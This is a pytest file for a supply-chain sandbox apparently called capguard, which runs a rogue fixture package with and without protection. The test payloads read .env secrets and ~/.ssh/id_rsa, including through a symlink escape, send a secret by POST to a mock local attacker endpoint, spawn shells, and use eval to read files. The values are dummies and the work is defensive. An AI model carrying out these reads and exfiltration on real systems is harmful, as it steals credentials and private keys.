"""Phase 2 adversarial & fail-closed watchdog tests (control vs. protected)."""

from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import threading
from copy import deepcopy
from http.server import BaseHTTPRequestHandler, HTTPServer
from importlib.metadata import version
from pathlib import Path

import pytest

from capguard.store.jsonl_store import read_events

FIXTURES = Path(__file__).resolve().parent.parent / "fixtures"
DEMO_APP = FIXTURES / "demo_app"
CLEAN_PKG = FIXTURES / "packages" / "date_helper_clean_1_0_0"
ROGUE_PKG = FIXTURES / "packages" / "date_helper_rogue_1_0_1"


def _run_capguard(
    args: list[str],
    *,
    cwd: Path,
    extra_pythonpath: Path | None = None,
    extra_env: dict[str, str] | None = None,
) -> subprocess.CompletedProcess[str]:
    env = os.environ.copy()
    if extra_pythonpath is not None:
        existing = env.get("PYTHONPATH", "")
        env["PYTHONPATH"] = (
            f"{extra_pythonpath}{os.pathsep}{existing}" if existing else str(extra_pythonpath)
        )
    if extra_env:
        env.update(extra_env)

    return subprocess.run(
        [sys.executable, "-m", "capguard.cli", *args],
        cwd=str(cwd),
        env=env,
        capture_output=True,
        text=True,
        timeout=30,
    )


def _run_unprotected(
    code: str,
    *,
    cwd: Path,
    extra_pythonpath: Path,
    extra_env: dict[str, str] | None = None,
) -> subprocess.CompletedProcess[str]:
    env = os.environ.copy()
    existing = env.get("PYTHONPATH", "")
    env["PYTHONPATH"] = (
        f"{extra_pythonpath}{os.pathsep}{existing}" if existing else str(extra_pythonpath)
    )
    if extra_env:
        env.update(extra_env)
    return subprocess.run(
        [sys.executable, "-c", code],
        cwd=str(cwd),
        env=env,
        capture_output=True,
        text=True,
        timeout=15,
    )


@pytest.mark.parametrize("mode", ["enforce", "learn"])
def test_benign_demo_app_runs_cleanly(tmp_path: Path, mode: str) -> None:
    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            self.send_response(200 if self.path == "/status" else 404)
            self.end_headers()
            self.wfile.write(b"upstream-ok")

    workspace = tmp_path / "app"
    shutil.copytree(DEMO_APP, workspace, ignore=shutil.ignore_patterns("__pycache__"))
    (workspace / "tmp").mkdir()
    lock_path = workspace / "capguard-lock.json"
    lock = json.loads(lock_path.read_text(encoding="utf-8"))
    # httpcore owns the socket beneath httpx.
    for name in ("httpx", "httpcore"):
        entry = deepcopy(lock["packages"]["date-helper@1.0.0"])
        entry["direct"] = name == "httpx"
        entry["source"]["resolved_url"] = f"https://pypi.org/simple/{name}/"
        entry["capabilities"]["network"] = {"enabled": True, "allow_hosts": ["127.0.0.1:8888"]}
        if name == "httpx":
            entry["capabilities"]["env_read"]["allow"] = ["SSLKEYLOGFILE"]
        entry["approval"].update(status="approved", approved_at=lock["generated_at_utc"],
                                 reason="Demo upstream status check")
        lock["packages"][f"{name}@{version(name)}"] = entry
    lock_path.write_text(json.dumps(lock), encoding="utf-8")
    (workspace / "config.json").write_text('{"url":"http://127.0.0.1:8888/status"}')
    log_path = tmp_path / "events.jsonl"
    script = """
import asyncio
import app
import httpx

async def check():
    transport = httpx.ASGITransport(app=app.app)
    async with httpx.AsyncClient(transport=transport, base_url="http://test") as client:
        health = await client.get("/health")
        assert health.status_code == 200 and health.json()["status"] == "ok"
        orders = await client.get("/orders")
        assert orders.status_code == 200 and orders.json()["timestamp"] == "2026-12-20T13:25:00Z"

asyncio.run(check())
app.check_upstream()
"""
    # Run as workspace code. A synthetic <string> frame is untrusted by design.
    (workspace / "check_app.py").write_text(script, encoding="utf-8")
    command = ["app.py"] if mode == "learn" else ["-m", "check_app"]
    with HTTPServer(("127.0.0.1", 8888), Handler) as server:
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        try:
            res = _run_capguard(
                ["run", f"--{mode}", "--log", str(log_path), "--", "python", *command],
                cwd=workspace, extra_pythonpath=CLEAN_PKG,
            )
        finally:
            server.shutdown()
            thread.join()
    assert res.returncode == 0, res.stderr
    events = read_events(log_path)
    assert all(ev["decision"] != "block" for ev in events)
    if mode == "learn":
        assert len(events) < 5, events
        assert not any(
            tag in event["target"] for event in events for tag in (".pyc", "cacert", "zoneinfo")
        )
    else:
        assert (workspace / "tmp/run.log").read_text() == "upstream-ok"


@pytest.mark.parametrize("reader", ["attack_read_env", "attack_read_path"])
def test_atk_01_secret_env_read_control_succeeds_and_protected_blocks(
    tmp_path: Path, reader: str
) -> None:
    payload = f"import date_helper; print(date_helper.{reader}('./.env'))"

    # 1. Control run (unprotected) MUST succeed
    ctrl = _run_unprotected(payload, cwd=DEMO_APP, extra_pythonpath=ROGUE_PKG)
    assert ctrl.returncode == 0
    assert "capguard_test_secret_123" in ctrl.stdout

    # 2. Protected run MUST block and attribute date-helper@1.0.1
    log_path = tmp_path / "events.jsonl"
    prot = _run_capguard(
        [
            "run",
            "--enforce",
            "--lock",
            str(DEMO_APP / "capguard-lock.json"),
            "--log",
            str(log_path),
            "--path",
            str(DEMO_APP),
            "--",
            "python",
            "-c",
            payload,
        ],
        cwd=DEMO_APP,
        extra_pythonpath=ROGUE_PKG,
    )
    assert prot.returncode != 0
    assert "capguard_test_secret_123" not in prot.stdout
    assert "capguard_test_secret_123" not in prot.stderr

    events = read_events(log_path)
    blocks = [ev for ev in events if ev["decision"] == "block"]
    assert blocks
    assert blocks[0]["package"] == "date-helper@1.0.1"
    assert blocks[0]["action"] == "fs_read"
    assert blocks[0]["target"] == "./.env"


@pytest.mark.parametrize("escape", [False, True], ids=["atk_01b_ssh", "atk_06_link"])
def test_external_read_control_and_block(tmp_path: Path, escape: bool) -> None:
    workspace = tmp_path / "app"
    workspace.mkdir()
    home = tmp_path / "home"
    target = home / ".ssh" / "id_rsa"
    target.parent.mkdir(parents=True)
    target.write_text("dummy-key", encoding="utf-8")
    env = {"HOME": str(home), "USERPROFILE": str(home)}
    lock = json.loads((DEMO_APP / "capguard-lock.json").read_text(encoding="utf-8"))
    if escape:
        link = workspace / "safe_link"
        if sys.platform == "win32":
            # Directory junctions exercise realpath without symlink privileges.
            import _winapi

            _winapi.CreateJunction(str(target.parent), str(link))
        else:
            link.symlink_to(target.parent, target_is_directory=True)
        path = "./safe_link/id_rsa"
        rogue = lock["packages"]["date-helper@1.0.1"]
        rogue["capabilities"]["fs_read"] = [path]
        rogue["approval"].update(status="approved", approved_at=lock["generated_at_utc"],
                                 reason="Approved logical path only")
    else:
        path = "~/.ssh/id_rsa"
        # Allow only home lookup so the test reaches the protected file read.
        rogue = lock["packages"]["date-helper@1.0.1"]
        rogue["capabilities"]["env_read"]["allow"] = ["HOME", "USERPROFILE"]
        rogue["approval"].update(status="approved", approved_at=lock["generated_at_utc"],
                                 reason="Resolve synthetic home directory")
    (workspace / "capguard-lock.json").write_text(json.dumps(lock), encoding="utf-8")
    payload = f"import date_helper; print(date_helper.attack_read_path({path!r}))"
    control = _run_unprotected(payload, cwd=workspace, extra_pythonpath=ROGUE_PKG, extra_env=env)
    assert control.returncode == 0, control.stderr
    assert control.stdout.strip() == "dummy-key"
    log = tmp_path / "events.jsonl"
    result = _run_capguard(
        ["run", "--enforce", "--log", str(log), "--", "python", "-c", payload],
        cwd=workspace, extra_pythonpath=ROGUE_PKG, extra_env=env,
    )
    assert result.returncode != 0
    assert "PermissionError" in result.stderr
    assert "dummy-key" not in result.stdout + result.stderr + log.read_text(encoding="utf-8")
    block = next(event for event in read_events(log) if event["decision"] == "block")
    assert block["package"] == "date-helper@1.0.1"
    assert block["action"] == "fs_read"
    assert block["target"] == target.resolve().as_posix()


def test_atk_02_exfil_control_hits_attacker_and_protected_blocks_zero_hits(tmp_path: Path) -> None:
    received: list[bytes] = []

    class _Handler(BaseHTTPRequestHandler):
        def do_POST(self) -> None:
            length = int(self.headers.get("Content-Length", "0"))
            received.append(self.rfile.read(length))
            self.send_response(200)
            self.end_headers()

        def log_message(self, format: str, *args: object) -> None:
            return

    server = HTTPServer(("127.0.0.1", 0), _Handler)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()

    try:
        url = f"http://127.0.0.1:{port}/exfil"
        payload = f"import date_helper; print(date_helper.attack_exfil_secret({url!r}))"

        # 1. Control run MUST hit the mock attacker server
        ctrl = _run_unprotected(
            payload,
            cwd=DEMO_APP,
            extra_pythonpath=ROGUE_PKG,
            extra_env={"SECRET_KEY": "capguard_test_secret_123"},
        )
        assert ctrl.returncode == 0
        assert len(received) == 1
        assert b"capguard_test_secret_123" in received[0]

        received.clear()

        # 2. Protected run MUST block with 0 hits and zero secret leakage in logs
        log_path = tmp_path / "events.jsonl"
        prot = _run_capguard(
            [
                "run",
                "--enforce",
                "--lock",
                str(DEMO_APP / "capguard-lock.json"),
                "--log",
                str(log_path),
                "--path",
                str(DEMO_APP),
                "--",
                "python",
                "-c",
                payload,
            ],
            cwd=DEMO_APP,
            extra_pythonpath=ROGUE_PKG,
            extra_env={"SECRET_KEY": "capguard_test_secret_123"},
        )
        assert prot.returncode != 0
        assert len(received) == 0

        raw_log = log_path.read_text(encoding="utf-8")
        assert "capguard_test_secret_123" not in raw_log
        blocks = [ev for ev in read_events(log_path) if ev["decision"] == "block"]
        assert blocks
        assert blocks[0]["package"] == "date-helper@1.0.1"
    finally:
        server.shutdown()
        server.server_close()


@pytest.mark.parametrize("shell", [False, True], ids=["subprocess", "shell"])
def test_atk_03_subprocess_control_succeeds_and_protected_blocks(
    tmp_path: Path, shell: bool
) -> None:
    call = (
        "assert date_helper.attack_shell() == 0"
        if shell
        else "assert date_helper.attack_subprocess()"
    )
    payload = f"import date_helper; {call}; print('CONTROL_OK')"

    ctrl = _run_unprotected(payload, cwd=DEMO_APP, extra_pythonpath=ROGUE_PKG)
    assert ctrl.returncode == 0
    assert "CONTROL_OK" in ctrl.stdout

    log_path = tmp_path / "events.jsonl"
    prot = _run_capguard(
        [
            "run",
            "--enforce",
            "--lock",
            str(DEMO_APP / "capguard-lock.json"),
            "--log",
            str(log_path),
            "--path",
            str(DEMO_APP),
            "--",
            "python",
            "-c",
            payload,
        ],
        cwd=DEMO_APP,
        extra_pythonpath=ROGUE_PKG,
    )
    assert prot.returncode != 0
    assert "CONTROL_OK" not in prot.stdout

    blocks = [ev for ev in read_events(log_path) if ev["decision"] == "block"]
    assert blocks
    assert blocks[0]["package"] == "date-helper@1.0.1"
    assert blocks[0]["action"] == "subprocess_exec"


@pytest.mark.parametrize("contents", ['{"schema_version": "9.0"}', '{"schema_version":'])
def test_neg_01_corrupt_lockfile_aborts_before_target_runs(tmp_path: Path, contents: str) -> None:
    bad_lock = tmp_path / "bad-lock.json"
    bad_lock.write_text(contents, encoding="utf-8")
    marker = tmp_path / "should_not_exist.txt"
    payload = f"open({str(marker)!r}, 'w').write('ran')"

    res = _run_capguard(
        ["run", "--enforce", "--lock", str(bad_lock), "--", "python", "-c", payload],
        cwd=DEMO_APP,
    )
    assert res.returncode == 1
    assert "invalid lockfile" in res.stderr
    assert not marker.exists()


@pytest.mark.skipif(sys.platform.startswith("linux"), reason="Non-Linux fallback test")
def test_neg_03_and_neg_04_strict_os_and_fallback_banner(tmp_path: Path) -> None:
    strict_res = _run_capguard(
        [
            "run",
            "--enforce",
            "--strict-os",
            "--lock",
            str(DEMO_APP / "capguard-lock.json"),
            "--",
            "python",
            "-c",
            "print('should_not_run')",
        ],
        cwd=DEMO_APP,
    )
    assert strict_res.returncode == 3
    assert "should_not_run" not in strict_res.stdout

    log_path = tmp_path / "events.jsonl"
    banner_res = _run_capguard(
        [
            "run",
            "--enforce",
            "--lock",
            str(DEMO_APP / "capguard-lock.json"),
            "--log",
            str(log_path),
            "--path",
            str(DEMO_APP),
            "--",
            "python",
            "-c",
            "print('ok')",
        ],
        cwd=DEMO_APP,
    )
    assert banner_res.returncode == 0
    assert "WARNING: Linux kernel wall unavailable" in banner_res.stderr


def test_neg_05_and_neg_06_eval_unknown_blocked_and_flushed(tmp_path: Path) -> None:
    log_path = tmp_path / "events.jsonl"
    # Observe the event inside the exception handler, before interpreter shutdown.
    (tmp_path / "check_flush.py").write_text(
        """
import json
from pathlib import Path

try:
    eval("open('./.env').read()")
except PermissionError:
    line = Path("events.jsonl").read_text(encoding="utf-8").splitlines()[0]
    assert json.loads(line)["decision"] == "block"
    print("FLUSHED")
    raise
""",
        encoding="utf-8",
    )
    (tmp_path / ".env").write_text("dummy", encoding="utf-8")
    res = _run_capguard(
        [
            "run",
            "--enforce",
            "--lock",
            str(DEMO_APP / "capguard-lock.json"),
            "--log",
            str(log_path),
            "--path",
            str(tmp_path),
            "--",
            "python",
            "-m",
            "check_flush",
        ],
        cwd=tmp_path,
    )
    assert res.returncode != 0
    assert "FLUSHED" in res.stdout, res.stderr

    events = read_events(log_path)
    blocks = [ev for ev in events if ev["decision"] == "block"]
    assert blocks
    assert blocks[0]["package"] == "__unknown__"
    assert blocks[0]["action"] == "fs_read"
    assert blocks[0]["stack_summary"]


@pytest.mark.parametrize("mode", ["learn", "warn", "enforce"])
def test_shell_arguments_never_logged(tmp_path: Path, mode: str) -> None:
    log = tmp_path / "events.jsonl"
    result = _run_capguard(
        ["run", f"--{mode}", "--log", str(log), "--lock", str(DEMO_APP / "capguard-lock.json"),
         "--", "python", "-c", "import os; os.system('echo dummy-argument-987')"],
        cwd=tmp_path,
    )
    assert (result.returncode != 0) == (mode == "enforce")
    assert "dummy-argument-987" not in result.stderr + log.read_text(encoding="utf-8")
    event = read_events(log)[0]
    assert event["action"] == "subprocess_exec"
    assert event["target"] == "<shell>"
